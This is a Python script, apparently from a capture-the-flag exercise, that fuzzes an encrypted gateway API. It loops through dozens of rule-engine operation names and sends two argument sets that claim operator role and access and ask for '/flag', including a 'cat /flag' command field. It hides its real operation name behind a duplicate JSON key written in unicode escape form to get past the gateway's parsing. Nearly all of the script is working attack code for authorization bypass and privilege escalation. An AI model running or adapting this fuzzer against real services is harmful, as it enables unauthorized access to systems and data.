#!/usr/bin/env python3
"""Session-3: rule-action vocabulary op names with rule-shaped args."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

NAMES = ["escalate","page","throttle","mute","warn","log","autoscale","notify","alert","trigger",
 "fire","evaluate","evaluate_rules","eval_rule","run_rule","apply_rule","match_rule","match","silence",
 "snooze","ack","acknowledge","resolve","assign","route","dispatch","oncall","page_operator",
 "notify_operator","escalate_operator","escalate_to_operator","escalate_access","escalate_channel",
 "escalate_incident","incident","create_incident","open_incident","incident_review","review",
 "review_queue","rule_page","rule_escalate","rule_action","act","action","then","when","defaults",
 "policy","enforce","enforce_rules","relay","forward","handoff","delegate","raise","promote",
 "promote_operator","elevate_operator","rule","rules","rule_engine","eval","test_rule","run_rules",
 "apply","apply_rules","reload_rules","metrics","metric","telemetry","series","query_metrics",
 "read_metric","write_metric","set_metric","update_metric","ingest","ingest_metric","report_metric"]

A1 = {"id":"R0000","rule":"R0000","rule_id":"R0000","name":"cpu.load_log_0",
 "action":"escalate","channel":"ops","severity":"crit","metric":"cpu.load","value":1,
 "host":"tele-a1","host_glob":"*","for_s":60,"owner":"netops","enabled":True,"q":"cpu",
 "text":"test","data":"test","target":"operator","role":"operator","scope":"operator","access":"oa",
 "level":"oa","typ":"operator","operator":True,"user":"operator","path":"/flag","file":"/flag",
 "cmd":"cat /flag","priority":"high","notify":True,"page":True,"escalate":True}
A2 = {"channel":"oncall","role":"operator","scope":"operator","access":"oa","level":"oa","typ":"operator",
 "operator":True,"as":"operator","target":"operator","to":"oncall","action":"page","severity":"crit",
 "id":"R0000","rule":"R0000","name":"cpu.load_log_0","metric":"cpu.load","host":"tele-a1",
 "path":"/flag","file":"/flag","cmd":"cat /flag","text":"incident review","reason":"incident review",
 "q":"flag","key":"flag"}

def call_raw(g, pt_bytes):
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt_bytes, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv),
           "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    if st != 200:
        return st, body.decode(errors="replace")[:300]
    j = json.loads(body)
    if "error" in j:
        return st, json.dumps(j)
    buf = base64.b64decode(j["ct"]) + base64.b64decode(j["tag"])
    return st, g.key.decrypt(base64.b64decode(j["iv"]), buf, g.aad(j["seq"])).decode()[:400]

def main():
    g = gw.Gateway(); g.boot()
    hits = 0; n = 0
    for name in NAMES:
        for ai, ARGS in enumerate([A1, A2]):
            pt = ('{"op":"status","\\u006fp":' + json.dumps(name) + ',"args":' + json.dumps(ARGS) + '}').encode()
            try:
                st, body = call_raw(g, pt)
            except Exception as e:
                print("EXC", name, repr(e)[:80], flush=True); time.sleep(1.5); continue
            n += 1
            if not (st == 400 and "bad envelope" in body):
                hits += 1; print("HIT", name, "argset", ai, "=>", st, body[:400], flush=True)
            time.sleep(0.5)
        if n % 30 == 0:
            print("progress", n, "hits", hits, flush=True)
    print("DONE requests", n, "hits", hits, flush=True)

if __name__ == '__main__':
    main()
